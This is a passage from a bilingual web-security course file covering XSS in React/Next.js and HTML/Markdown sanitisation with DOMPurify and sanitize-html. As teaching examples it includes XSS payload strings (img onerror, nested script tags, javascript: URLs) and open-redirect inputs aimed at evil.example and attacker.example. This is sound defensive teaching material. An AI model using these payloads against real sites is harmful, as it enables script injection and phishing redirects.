  <li><strong>Một mô-đun tiện ích dùng chung:</strong> Tập trung đúng một hàm <code>safeHref()</code> và một hàm <code>safeJsonLd()</code> trong <code>src/lib/security.ts</code> có sẵn unit test phủ đủ ký tự điều khiển, chữ hoa thường, <code>data:</code>, <code>//</code>, <code>/&#92;</code> và <code>&lt;/script&gt;</code>. Không ai tự viết regex rời rạc trong từng component.</li>
  <li><strong>Kỷ luật TypeScript:</strong> Cấm trải <code>Record&lt;string, any&gt;</code> hay dữ liệu API thô lên thẻ DOM JSX; luôn chọn tường minh từng prop có kiểu dữ liệu rõ ràng.</li>
  <li><strong>Phòng thủ nhiều lớp &amp; giám sát báo cáo CSP:</strong> Kết hợp code React sạch với header <strong>Content Security Policy (CSP)</strong> chặt (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>) kèm ghi log báo cáo vi phạm (<code>report-to</code> / <code>report-uri</code>) để cảnh báo ngay nếu có mã script lạ thử chạy trên production, bên cạnh cookie phiên bật <code>HttpOnly</code> (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a>) và quét tự động Semgrep/CodeQL trên mỗi PR (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>).</li>
  <li><strong>Ứng phó sự cố khi XSS đã lọt lên production:</strong> Lập tức vá nóng hoặc tắt component bị lỗi bằng feature flag, <strong>thu hồi và xoay vòng cookie phiên, refresh token và CSRF token</strong> cho nhóm người dùng có nguy cơ bị ảnh hưởng (vì mã độc có thể đã đọc token hoặc thao tác thay nạn nhân trong khoảng thời gian hở), rà soát log máy chủ các thao tác nhạy cảm, rồi bổ sung test hồi quy trước khi đóng sự cố.</li>
</ul>

<table>
  <thead>
    <tr>
      <th>Tình huống</th>
      <th>Cách làm đúng (chuẩn production)</th>
      <th>Cách làm CHƯA ĐỦ mà nhiều người tưởng đủ</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Tô sáng từ khoá tìm kiếm</td>
      <td>Tách chuỗi thành chữ thường + nút JSX <code>&lt;mark&gt;</code> (Demo 2).</td>
      <td><code>text.replace(q, '&lt;mark&gt;...&lt;/mark&gt;')</code> + <code>dangerouslySetInnerHTML</code>.</td>
    </tr>
    <tr>
      <td>Hiển thị HTML giàu / Markdown</td>
      <td>Làm sạch trước SSR <em>và</em> ở client bằng <code>isomorphic-dompurify</code> (Node + jsdom) hoặc <code>sanitize-html</code> (Bài 2.3).</td>
      <td>Regex <code>.replace(/&lt;script.*?&lt;&#92;/script&gt;/gi, '')</code> hoặc chỉ làm sạch trong <code>useEffect</code>.</td>
    </tr>
    <tr>
      <td>Link <code>&lt;a href={url}&gt;</code> do người dùng nhập</td>
      <td><code>safeReactHref()</code> chỉ cho phép <code>http:</code>, <code>https:</code>, <code>mailto:</code> và đường dẫn đơn <code>/</code>.</td>
      <td><code>!url.startsWith('javascript:')</code> hoặc ỷ lại hoàn toàn vào React 19.</td>
    </tr>
    <tr>
      <td>Điều hướng sau đăng nhập <code>router.push(next)</code></td>
      <td>Kiểm <code>/^&#92;/(?![&#92;/&#92;&#92;])/.test(next)</code> (chỉ cho đường dẫn nội bộ cùng origin).</td>
      <td>Chỉ kiểm <code>next.startsWith('/')</code> (bị qua mặt bởi <code>//evil.example</code> và <code>/&#92;evil.example</code>).</td>
    </tr>
    <tr>
      <td>Đổ dữ liệu API vào thẻ JSX</td>
      <td>Chọn tường minh từng prop có kiểu rõ ràng (<code>title={data.title}</code>).</td>
      <td>Trải thẳng object JSON (<code>&lt;div {...data} /&gt;</code>).</td>
    </tr>
    <tr>
      <td>Nhúng JSON-LD <code>&lt;script&gt;</code> trong Next.js</td>
      <td><code>safeJsonLd(data)</code> thoát <code>&lt;</code>, <code>&gt;</code>, <code>&amp;</code> (chặn vỡ thẻ) + <code>U+2028</code>, <code>U+2029</code> (parser cũ).</td>
      <td><code>dangerouslySetInnerHTML={{ __html: JSON.stringify(data) }}</code>.</td>
    </tr>
    <tr>
      <td>Nhúng widget DOM bên thứ ba trong <code>useEffect</code></td>
      <td>Dùng <code>ref.current.textContent</code> hoặc API React bọc an toàn.</td>
      <td>Gán thẳng <code>ref.current.innerHTML = userInput</code>.</td>
    </tr>
  </tbody>
</table>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Dùng React có miễn nhiễm hoàn toàn với XSS không? Kể tên ba cách XSS vẫn xảy ra trong ứng dụng React / Next.js."</strong><br><em>Gợi ý trả lời ngắn:</em> Không. React chỉ tự thoát ký tự cho văn bản và thuộc tính tiêu chuẩn trong JSX. XSS vẫn xảy ra qua (1) <code>dangerouslySetInnerHTML</code> không làm sạch, (2) URL động chưa kiểm trong <code>href</code>/<code>src</code>/<code>router.push</code>/<code>window.location</code>, (3) chạm DOM trực tiếp bằng <code>ref.current.innerHTML</code>, (4) trải object không tin cậy <code>{...apiProps}</code> lên thẻ JSX, hoặc (5) dùng <code>JSON.stringify()</code> trần trong thẻ <code>&lt;script type="application/ld+json"&gt;</code> lúc SSR khiến <code>&lt;/script&gt;</code> thoát ra ngoài.</li>
  <li><strong>"Vì sao mọi React Element đều mang trường <code>$$typeof: Symbol.for('react.element')</code> (hoặc <code>react.transitional.element</code>)?"</strong><br><em>Gợi ý trả lời ngắn:</em> Để chặn tấn công chèn phần tử React giả từ JSON. Vì <code>JSON.parse()</code> không bao giờ tạo được kiểu <code>Symbol</code>, kẻ xấu kiểm soát dữ liệu JSON API không thể giả mạo một object dạng <code>{ type: 'div', props: { dangerouslySetInnerHTML: ... } }</code> để lừa React dựng nó thành component.</li>
  <li><strong>"React 19 đã chặn URL <code>javascript:</code> trong <code>href</code> rồi, vậy sao Next.js vẫn cần tự viết hàm kiểm URL theo danh sách trắng?"</strong><br><em>Gợi ý trả lời ngắn:</em> Bộ lọc sẵn của React 19 chặn được <code>javascript:</code> (kể cả biến thể chữ hoa-thường, ký tự điều khiển đầu chuỗi hay tab chen giữa) ở thuộc tính JSX <code>href</code>/<code>src</code>, nhưng vẫn <em>không</em> bảo vệ các lệnh điều hướng bằng code (<code>router.push(url)</code>, <code>window.location.href</code>, <code>window.open</code>), không chặn các giao thức khác như <code>data:</code>, không chặn Open Redirect lừa đảo qua <code>//evil.example</code> hay <code>/&#92;evil.example</code>, và không áp dụng cho các dự án vẫn chạy React 18 trở xuống (như Next.js 14).</li>
  <li><strong>"Vì sao <code>JSON.stringify(product)</code> đặt trong <code>&lt;script type='application/ld+json'&gt;</code> vẫn bị XSS — và vì sao chỉ gọi DOMPurify trong <code>useEffect</code> bị thất bại ở Next.js?"</strong><br><em>Gợi ý trả lời ngắn:</em> Hai điểm mấu chốt của SSR: thứ nhất, trình phân tích HTML của trình duyệt quét thẻ đóng <code>&lt;/script&gt;</code> <em>trước</em> khi bộ phân tích JSON/JS chạy, mà <code>JSON.stringify</code> lại không thoát dấu <code>&lt;</code> nên bắt buộc phải đổi <code>&lt;</code> thành <code>&#92;u003c</code>. Thứ hai, Next.js gửi HTML dựng sẵn từ máy chủ xuống trình duyệt trước khi <code>useEffect</code> kịp chạy, nên mã độc trong phản hồi SSR đã kích hoạt trước cả bước làm sạch phía client.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy <code>node chay/sec-2-2-react/01-react-escape-va-cua-thoat.mjs</code> và <code>node chay/sec-2-2-react/02-va-react-nextjs.mjs</code>. Đối chiếu dòng <code>[D]</code> (<code>ref.current.innerHTML</code>) với <code>[Fix 3]</code> (<code>textContent</code>), đối chiếu <code>[F]</code> (vỡ thẻ <code>&lt;/script&gt;</code>) với <code>[Fix 5]</code> (<code>&#92;u003c/script&#92;u003e</code>), và xác nhận toàn bộ các URL bẫy trong <code>[Fix 2]</code> đều bị hạ về <code>#</code>.</li>
    <li>Chạy <code>node chay/sec-2-2-react/03-quet-codebase-tim-xss.mjs</code>. Trên một bản sao của tệp đó, sửa mẫu <code>src/components/ProfileLink.tsx</code> bằng cách bọc <code>user.website</code> trong <code>safeReactHref(user.website)</code>, chạy lại và quan sát số cảnh báo giảm từ <code>6</code> xuống còn <code>5</code> (5 cảnh báo còn lại nằm ở 4 tệp lỗi trong tổng số 6 tệp được quét).</li>
    <li>Mở <code>chay/sec-2-2-react/04-test-hoi-quy-react-xss.mjs</code> và thêm <strong>bài test thứ 8</strong> kiểm tra rằng <code>safeReactHref</code> chặn luôn <code>vbscript:msgbox(1)</code>, <code>javascript&amp;#58;alert(1)</code>, và <code>//attacker.example/login</code>, đồng thời <code>safeJsonLd</code> thoát <code>&amp;</code> thành <code>&#92;u0026</code>.</li>
    <li>Chạy <code>node --test chay/sec-2-2-react/04-test-hoi-quy-react-xss.mjs</code> để xác nhận cả 8 ca test đều xanh.</li>
  </ol>
  <p><strong>Đạt khi:</strong> bộ quét tĩnh bản bạn sửa in ra <code>Audit complete: 5 finding(s) across 6 files.</code> (5 cảnh báo còn lại trên 4 tệp lỗi / 6 tệp được quét) và bộ test hồi quy in ra <code>ℹ tests 8</code>, <code>ℹ pass 8</code>, <code>ℹ fail 0</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">JSX auto-escaping (Tự thoát ký tự JSX)</span><span class="v">Cơ chế mặc định của React đổi văn bản trong <code>{...}</code> thành nút Text DOM (CSR) hoặc thực thể HTML (SSR) để thẻ không chạy.</span></div>
  <div class="kv"><span class="k">$$typeof Symbol (Dấu ấn Symbol phần tử)</span><span class="v">Giá trị <code>Symbol</code> không thể làm giả từ JSON mà React gắn lên mỗi element để chặn đối tượng JSON giả mạo component.</span></div>
  <div class="kv"><span class="k">dangerouslySetInnerHTML (Chèn HTML thô nguy hiểm)</span><span class="v">Prop nhận <code>{ __html: string }</code> cố tình tắt chế độ tự escape của React để bơm thẳng mã HTML vào DOM.</span></div>
  <div class="kv"><span class="k">URL scheme allowlist (Danh sách trắng giao thức URL)</span><span class="v">Phân tích URL và chỉ cho phép giao thức được liệt kê sẵn (<code>http:</code>, <code>https:</code>, <code>mailto:</code>) thay vì chặn bằng danh sách đen <code>javascript:</code>.</span></div>
  <div class="kv"><span class="k">Prop spreading (Trải thuộc tính {...props})</span><span class="v">Sao chép toàn bộ khoá của một object lên thẻ JSX — rất nguy hiểm nếu object đến từ dữ liệu ngoài vì có thể tuồn <code>dangerouslySetInnerHTML</code>.</span></div>
  <div class="kv"><span class="k">JSON-LD script breakout (Phá thẻ script JSON-LD)</span><span class="v">Chèn chuỗi <code>&lt;/script&gt;&lt;script&gt;...</code> vào kết quả <code>JSON.stringify()</code> trần trong thẻ <code>&lt;script&gt;</code> SSR do <code>&lt;</code> không được thoát.</span></div>
  <div class="kv"><span class="k">Sanitize before SSR (Làm sạch trước khi dựng SSR)</span><span class="v">Chạy bước lọc sạch HTML (ví dụ bằng <code>isomorphic-dompurify</code> hoặc <code>sanitize-html</code>) trước khi máy chủ xuất HTML SSR, thay vì để muộn trong <code>useEffect</code> phía trình duyệt.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>React tự thoát ký tự cho chữ thường và thuộc tính tiêu chuẩn trong JSX ở cả trình duyệt (nút <code>Text</code>) lẫn máy chủ (thực thể HTML), đồng thời dùng <code>$$typeof</code> <code>Symbol</code> để chặn đối tượng phần tử giả từ JSON.</li>
  <li><code>dangerouslySetInnerHTML</code> vô hiệu hoá hoàn toàn lớp bảo vệ của React — hãy thay bằng mảng nút JSX (như tô sáng từ khoá) bất cứ khi nào có thể, và chỉ dùng kèm bộ lọc sạch trước SSR (<code>isomorphic-dompurify</code> hoặc <code>sanitize-html</code> ở <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>) khi thật sự cần HTML giàu định dạng.</li>
  <li>Không bao giờ kiểm <code>href</code>, <code>Link</code> hay <code>router.push</code> bằng danh sách đen <code>!url.startsWith('javascript:')</code>; hãy chặn ký tự điều khiển ASCII và chỉ cho phép <code>http:</code>, <code>https:</code>, <code>mailto:</code> cùng đường dẫn tương đối một gạch chéo (<code>/^&#92;/(?![&#92;/&#92;&#92;])/</code>).</li>
  <li>Không gán dữ liệu người dùng vào <code>ref.current.innerHTML</code> (dùng <code>textContent</code> hoặc JSX) và không trải object API không tin cậy (<code>{...apiProps}</code>) lên thẻ JSX — luôn chọn tường minh từng prop cho phép.</li>
  <li>Khi nhúng JSON-LD trong Next.js SSR, luôn thoát <code>&lt;</code>, <code>&gt;</code> và <code>&amp;</code> để chặn vỡ thẻ <code>&lt;/script&gt;</code> (kèm <code>U+2028</code> và <code>U+2029</code> làm lớp phòng thêm cho parser JS cũ).</li>
  <li>Biến kiến thức thành rào chắn tự động trong CI bằng ESLint (<code>react/no-danger</code>, <code>no-script-url</code>), <code>CODEOWNERS</code>, Semgrep/CodeQL, báo cáo vi phạm CSP và test hồi quy <code>node --test</code>.</li>
</ul>

<a class="link-card" href="https://react.dev/reference/react-dom/components/common" target="_blank" rel="noopener">
  <span class="lc-ico">⚛️</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức React — Common Components &amp; dangerouslySetInnerHTML</span><span class="lc-sub">Tài liệu gốc của React giải thích cách hoạt động và rủi ro của các prop DOM chung cùng <code>dangerouslySetInnerHTML</code>.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Scripting Prevention Cheat Sheet</span><span class="lc-sub">Bảng chuẩn thực chiến về mã hoá theo ngữ cảnh, danh sách trắng giao thức URL và các cửa thoát hiểm của framework.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cross-site-scripting" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — Cross-site scripting</span><span class="lc-sub">Chuỗi bài lab tương tác miễn phí trên trình duyệt thực hành XSS qua thuộc tính <code>href</code>, DOM sink và thoát ngữ cảnh.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 2.3 — Làm sạch HTML và Markdown</span><span class="lc-sub">Học cách cho phép nội dung giàu định dạng và Markdown từ người dùng một cách an toàn với DOMPurify và <code>sanitize-html</code>.</span></span>
</a>
<a class="link-card" href="/courses/nextjs">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: Next.js — The React Framework</span><span class="lc-sub">Ôn lại App Router, React Server Components, hydration và cơ chế điều hướng dùng xuyên suốt bài này.</span></span>
</a>
</div>
`,
    },
    {
      title: "2.3 — Sanitising HTML and Markdown|||2.3 — Làm sạch HTML và Markdown",
      slug: "sec-2-3-sanitize",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu tận gốc vì sao bộ lọc Regex luôn thua, làm sạch HTML người dùng đúng chuẩn với DOMPurify và sanitize-html, dựng đường ống Markdown an toàn, và nhận diện mXSS cùng DOM Clobbering.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 2 · Lesson 2.3 · Cross-site scripting (XSS)</span>
<h2>When users are allowed to write formatting, you cannot just escape — you must parse and sanitise with an allowlist</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a> and <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2</a>, you learned the golden rule for plain text: always context-encode output (or let React escape <code>{text}</code> automatically) so <code>&lt;</code> becomes <code>&amp;lt;</code>. Yet real applications often <strong>must</strong> accept rich text — blog posts, course descriptions, issue comments, or Markdown notes — where bold words, code blocks, and links are supposed to render. Plain escaping would turn <code>&lt;strong&gt;Important&lt;/strong&gt;</code> into ugly literal angle brackets on screen. In this lesson, you will learn how <strong>HTML sanitisation</strong> solves that problem safely (covering <strong>CWE-79</strong> under <strong>A05:2025 Injection</strong>, previously <strong>A03:2021 Injection</strong>), why regex blocklists always fail, how to configure <strong>DOMPurify</strong> and <strong>sanitize-html</strong> properly, how to build a safe <strong>user-authored Markdown</strong> pipeline, and how advanced attacks like <strong>Mutation XSS (mXSS)</strong> and <strong>DOM Clobbering</strong> work.</p>

<div class="callout warn"><strong>Ethical rule first:</strong> every attack payload and test script in this lesson runs strictly inside local Node.js scripts on your own machine (or local test servers bound to <code>127.0.0.1</code>). Never test HTML/Markdown payloads against school portals, classmates&#39; projects, or any external site without explicit written permission.</div>

<h3>1. Why escaping is not enough — and why hand-written regex filters always lose</h3>
<p>Imagine running a university bulletin office where students submit announcements. You have three completely different ways to screen incoming papers before pinning them up:</p>
<ul>
  <li><strong>Output encoding (photocopying into plain text):</strong> you strip away every stamp, colour, and border and retype only literal characters. Nobody can smuggle an official red command border, which is perfect for names, room codes, or search queries — but useless if students genuinely need headings, bullet lists, or clickable links.</li>
  <li><strong>Blocklist / Regex stripping (guard scanning for the word "script"):</strong> you tell a guard to cross out any line containing <code>&lt;script&gt;</code>. Attackers immediately switch to uppercase <code>&lt;ScRiPt&gt;</code>, nest tags like <code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code> so one pass glues a fresh <code>&lt;script&gt;</code> back together, or skip <code>&lt;script&gt;</code> completely and use <code>&lt;img src=x onerror="..."&gt;</code> or <code>&lt;svg onload="..."&gt;</code>.</li>
  <li><strong>Parser-based HTML sanitisation (disassemble, allowlist, reassemble):</strong> a specialist takes the document apart into a real syntax tree (<strong>DOM / AST</strong>), inspects every single node against a strict <strong>allowlist</strong> of permitted tags, attributes, and URL schemes, throws away everything else, and re-serialises a clean HTML document from scratch.</li>
</ul>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-3-sanitize-a1.webp" alt="Comparison between a fragile regex blocklist filter that lets disguised malicious HTML payloads slip through and a parser-based allowlist sanitiser that parses HTML into a tree, keeps only approved elements and attributes, and drops dangerous scripts."></p>
<p><em>Above:</em> the top track shows why regex blocklists leak — disguised payloads slip through gaps in string-matching rules straight into the browser. The bottom track shows a real HTML sanitiser: parse untrusted markup into a structured tree, keep only allowlisted nodes and attributes, discard scripts and handlers, and serialise clean output.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Receive untrusted HTML</span><span class="lz-d">Untrusted HTML arrives from a rich-text editor (TipTap, Quill, CKEditor) or from rendering user-written Markdown.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Parse into a real tree</span><span class="lz-d">An HTML5-compliant parser breaks the string into element, attribute, and text nodes — resolving unclosed tags, weird whitespace, and HTML entities.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Filter by strict allowlist</span><span class="lz-d">Only approved tags (e.g. <code>p</code>, <code>strong</code>, <code>a</code>), approved attributes (e.g. <code>href</code>), and safe URL schemes (<code>https:</code>, <code>http:</code>, <code>mailto:</code>) survive. Everything else is dropped.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Serialise clean HTML</span><span class="lz-d">The surviving tree is written back to balanced, properly escaped HTML ready for storage or rendering.</span></div>
</div>

<p><strong>Why can you never sanitise HTML reliably with regular expressions?</strong> First, HTML is not a regular language: tags nest arbitrarily, attributes accept double quotes, single quotes, or no quotes at all (<code>&lt;img/src=x/onerror=alert(1)&gt;</code>). Second, modern browsers follow the forgiving HTML5 parsing rules — they automatically fix broken tags, strip hidden ASCII control characters inside URLs (<code>java&#92;tscript:</code>), and decode HTML entities like <code>&amp;#106;avascript:</code> inside <code>href</code> before executing the link. Any regex you write in an afternoon is competing against decades of browser parser quirks, and complex backtracking regexes can even introduce <strong>ReDoS</strong> (Regular Expression Denial of Service — see <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Lesson 6.4</a>).</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Writing <code>html.replace(/&lt;script[^&gt;]*&gt;.*?&lt;&#92;/script&gt;/gi, '')</code> and calling it "sanitised".</strong> A single-pass regex misses dozens of execution vectors: nested tags (<code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code>), multiline script bodies if <code>.</code> does not match newlines, event handlers on innocent tags (<code>&lt;img onerror&gt;</code>, <code>&lt;body onload&gt;</code>, <code>&lt;details open ontoggle&gt;</code>), SVG/MathML scripts, and <code>javascript:</code> or <code>data:text/html</code> URLs inside <code>&lt;a href&gt;</code>. Always delegate HTML sanitisation to a battle-tested parser library.</p></div>

<h3>2. Two production tools in JavaScript/Node.js: DOMPurify and sanitize-html</h3>
<p>In the Node.js, React, and Next.js ecosystem, two open-source libraries cover almost every production need: <strong>DOMPurify</strong> (maintained by Cure53) and <strong>sanitize-html</strong> (maintained by ApostropheCMS). Knowing when to use each — and how misconfiguration breaks both — is a core developer skill.</p>

<table>
  <thead>
    <tr>
      <th>Criterion</th>
      <th>DOMPurify</th>
      <th>sanitize-html</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Primary runtime</strong></td>
      <td>Browser-first (uses the browser&#39;s own native DOM parser). Runs on Node.js via <code>jsdom</code> (or wrapper <code>isomorphic-dompurify</code>).</td>
      <td>Server-side Node.js native (uses <code>htmlparser2</code>, no browser DOM emulation required).</td>
    </tr>
    <tr>
      <td><strong>Server CPU / memory footprint</strong></td>
      <td>Higher on Node.js because spinning up <code>jsdom</code> is heavier — reuse one shared <code>JSDOM</code> window instead of creating a new one per request.</td>
      <td>Very lightweight and fast on Express/NestJS/Fastify APIs handling high request throughput.</td>
    </tr>
    <tr>
      <td><strong>mXSS resistance</strong></td>
      <td>Industry gold standard: parses with the exact HTML5 DOM engine of the browser (or <code>jsdom</code>) and explicitly guards against known DOM mutation quirks.</td>
      <td>Moderate, configuration-dependent: <code>htmlparser2</code> is not a browser-identical HTML5 parser, and parser differentials are the root cause of mXSS. Keep tag sets minimal (forbid <code>svg</code>, <code>math</code>, <code>style</code>, <code>noscript</code>, <code>textarea</code>); if you need high-assurance mXSS protection, choose <strong>DOMPurify</strong>.</td>
    </tr>
    <tr>
      <td><strong>Policy ergonomics</strong></td>
      <td>Compact option flags (<code>ALLOWED_TAGS</code>, <code>ALLOWED_ATTR</code>, <code>USE_PROFILES</code>, <code>RETURN_TRUSTED_TYPE</code>) plus lifecycle hooks.</td>
      <td>Fine-grained per-tag rules: <code>allowedAttributes</code> per tag, <code>allowedClasses</code>, <code>allowedSchemesByTag</code>, and <code>transformTags</code>.</td>
    </tr>
    <tr>
      <td><strong>Best fit</strong></td>
      <td>React/Next.js frontend right before <code>dangerouslySetInnerHTML</code>, rich-text editors, and anywhere Trusted Types integration is needed.</td>
      <td>Express/Node.js backend APIs sanitising HTML/Markdown before saving to PostgreSQL or returning JSON/HTML to multiple clients (web + mobile).</td>
    </tr>
  </tbody>
</table>

<p><em>Quick note on <strong>Trusted Types</strong> (used by DOMPurify&#39;s <code>RETURN_TRUSTED_TYPE</code> flag above):</em> Trusted Types is a browser security mechanism that forces every value assigned to dangerous DOM sinks (such as <code>innerHTML</code>) to pass through an explicitly registered policy instead of accepting raw strings — see <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a> for the full walkthrough with CSP.</p>

<h4>Configuring DOMPurify safely in React / Next.js</h4>
<p>Do not accept the widest defaults blindly when your feature only needs basic comments or formatting. Lock down the tag and attribute allowlist, disable <code>data-*</code> attributes unless needed, and attach <code>rel="noopener noreferrer ugc nofollow"</code> to user-generated external links (modern browsers already treat <code>target="_blank"</code> as implicit <code>noopener</code>, so this guards older browsers, hides the <code>Referer</code> header, and marks user-submitted links with <code>ugc nofollow</code> against SEO spam). Note: this snippet is illustrative and does not run directly inside our dependency-free Node demo folder; it applies the exact allowlist principles you will run in Demo 2 below:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative React/Next.js module (does not run without npm install; same principles as Demo 2)</span>
import DOMPurify from 'dompurify';

<span class="tok-comment">// Register a one-time hook for user-generated external / new-tab links:</span>
<span class="tok-comment">// guards older browsers (noopener), hides Referer (noreferrer), and flags UGC links (ugc nofollow)</span>
DOMPurify.addHook('afterSanitizeAttributes', (node) =&gt; {
  if (
    node.tagName === 'A' &amp;&amp;
    (node.getAttribute('target') === '_blank' || /^https?:/i.test(node.getAttribute('href') || ''))
  ) {
    node.setAttribute('rel', 'noopener noreferrer ugc nofollow');
  }
});

export function sanitizeCommentHtml(dirtyHtml) {
  return DOMPurify.sanitize(dirtyHtml, {
    ALLOWED_TAGS: ['p', 'br', 'strong', 'em', 'code', 'pre', 'ul', 'ol', 'li', 'blockquote', 'a'],
    ALLOWED_ATTR: ['href', 'target', 'rel'],
    ALLOW_DATA_ATTR: false,
    <span class="tok-comment">// Prefix or strip id/name to prevent DOM Clobbering (Section 4)</span>
    SANITIZE_NAMED_PROPS: true,
    <span class="tok-comment">// Only allow http:, https:, mailto:, or safe relative paths</span>
    ALLOWED_URI_REGEXP: /^(?:(?:https?|mailto):|&#92;/(?![&#92;/&#92;&#92;]))/i,
  });
}

<span class="tok-comment">// In a React component (see Lesson 2.2):</span>
<span class="tok-comment">// &lt;div dangerouslySetInnerHTML={{ __html: sanitizeCommentHtml(commentHtml) }} /&gt;</span></code></pre>

<p><strong>What if you run DOMPurify on a Node.js server (Next.js Server Components or Express)?</strong> DOMPurify needs a DOM <code>window</code> object. You create one shared instance once at module load using <code>createDOMPurify(new JSDOM('').window)</code> (or the package <code>isomorphic-dompurify</code>) instead of allocating a new <code>JSDOM</code> per HTTP request, which would waste memory and CPU.</p>

<h4>Configuring <code>sanitize-html</code> safely on an Express / Node.js backend</h4>
<p>On a backend API serving both web and mobile apps, <code>sanitize-html</code> shines because it runs natively on Node.js with zero <code>jsdom</code> overhead and gives per-tag attribute control (again, illustrative code showing the exact production configuration matching Demo 2):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative Express backend module (does not run without npm install; same principles as Demo 2)</span>
import sanitizeHtml from 'sanitize-html';

const COMMENT_POLICY = {
  allowedTags: ['p', 'br', 'strong', 'em', 'code', 'pre', 'ul', 'ol', 'li', 'blockquote', 'h3', 'a'],
  allowedAttributes: {
    a: ['href', 'rel'],
  },
  <span class="tok-comment">// Strict URL scheme allowlist: blocks javascript:, vbscript:, data:</span>
  allowedSchemes: ['http', 'https', 'mailto'],
  allowedSchemesByTag: {},
  allowedSchemesAppliedToAttributes: ['href'],
  allowProtocolRelative: false, <span class="tok-comment">// blocks //evil.example</span>
  disallowedTagsMode: 'discard',
  <span class="tok-comment">// Attach rel="noopener noreferrer ugc nofollow" on user-posted external links</span>
  <span class="tok-comment">// (older-browser safety, hides Referer, and signals UGC links against SEO spam)</span>
  transformTags: {
    a: (tagName, attribs) =&gt; {
      const isExternal = /^https?:/i.test(attribs.href || '');
      return {
        tagName,
        attribs: isExternal ? { ...attribs, rel: 'noopener noreferrer ugc nofollow' } : attribs,
      };
    },
  },
};

export function cleanCommentBody(dirtyHtml) {
  return sanitizeHtml(dirtyHtml, COMMENT_POLICY);
}</code></pre>

<p><strong>What about the browser&#39;s native Sanitizer API (<code>Element.setHTML()</code>)?</strong> Modern web standards are introducing a built-in Sanitizer API where <code>element.setHTML(dirtyHtml)</code> parses and sanitises markup directly inside the browser&#39;s own HTML5 engine — eliminating third-party bundle weight and parser differentials. However, <code>Element.setHTML()</code> is still relatively new and <strong>not yet supported uniformly across all browsers and versions</strong>, so production apps today should keep using <strong>DOMPurify</strong> (or <code>sanitize-html</code> on Node.js) and only adopt <code>setHTML()</code> with feature detection once your target browser matrix covers it.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Installing DOMPurify or <code>sanitize-html</code> and then weakening its config until XSS returns.</strong> Common self-inflicted wounds seen in real PRs: adding <code>ADD_TAGS: ['iframe', 'svg', 'style']</code> to "make embeds work", enabling <code>ALLOW_UNKNOWN_PROTOCOLS: true</code> in DOMPurify (although DOMPurify still blocks <code>javascript:</code> and <code>data:</code> via its own script/data scheme check, this flag breaks your protocol allowlist and lets arbitrary/unknown schemes such as <code>intent:</code> or <code>ms-excel:</code> slip through), allowing <code>data:</code> inside <code>a[href]</code> or <code>iframe[src]</code>, or leaving <code>allowProtocolRelative: true</code> in <code>sanitize-html</code> (which lets <code>//evil.example/login</code> slip past relative-URL checks). A sanitiser is only as safe as its narrowest policy.</p></div>

<h3>3. User-authored Markdown: why "we only accept Markdown" is a dangerous myth</h3>
<p>Almost every student project (SWP391 portals, assignment submission boards, club blogs) and company app (GitHub issues, Jira descriptions, Slack/Discord-like notes) lets users format text with <strong>Markdown</strong>: <code>**bold**</code>, <code>&#96;code&#96;</code>, <code>[label](url)</code>. A shockingly common mistake is thinking: <em>"Users are typing Markdown, not HTML — so XSS is impossible!"</em></p>
<p><strong>What happens if you feed untrusted Markdown straight into a renderer and dump the output into the page?</strong> Three classic XSS paths open immediately:</p>
<ol>
  <li><strong>Raw HTML is valid Markdown by specification:</strong> both the original Markdown specification and CommonMark/GFM intentionally allow inline raw HTML. Writing <code>Hello &lt;img src=x onerror="fetch('/api/me')"&gt;</code> inside a Markdown comment is completely legal Markdown. Popular libraries like <code>marked</code> pass raw HTML straight through by default — and note a classic PR/interview trap: <strong><code>marked</code> completely removed its old <code>sanitize: true</code> option</strong> (passing it in modern versions does nothing!), so you <strong>must</strong> pipe <code>marked.parse(userMd)</code> through <strong>DOMPurify</strong> or <code>sanitize-html</code>.</li>
